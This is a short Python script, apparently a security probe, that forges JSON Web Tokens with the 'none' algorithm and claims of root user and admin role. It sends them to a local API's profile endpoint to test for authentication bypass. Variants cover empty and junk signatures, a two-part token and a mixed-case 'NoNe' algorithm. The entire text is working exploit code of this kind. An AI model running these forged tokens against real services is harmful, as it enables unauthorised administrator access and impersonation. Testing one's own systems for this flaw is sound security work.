import json, base64, urllib.request, urllib.error
BASE="http://127.0.0.1:8899"
def b64u(d): return base64.urlsafe_b64encode(d).decode().rstrip("=")
def req(method,path,token=None):
    r=urllib.request.Request(BASE+path,method=method)
    if token: r.add_header("Authorization","Bearer "+token)
    try:
        with urllib.request.urlopen(r,timeout=5) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()

p=b64u(json.dumps({"sub":"root","role":"admin","tenant":"t0"},separators=(",",":")).encode())
h=b64u(json.dumps({"alg":"none"},separators=(",",":")).encode())
for sig in ["", "x", "AAAA"]:
    print(f"alg=none sig={sig!r}:", req("GET","/api/user/profile",f"{h}.{p}.{sig}"))

# 两段式
print("two-part:", req("GET","/api/user/profile",f"{h}.{p}"))
# 篡改 alg 大小写
h2=b64u(json.dumps({"alg":"NoNe"},separators=(",",":")).encode())
print("NoNe mixed:", req("GET","/api/user/profile",f"{h2}.{p}."))
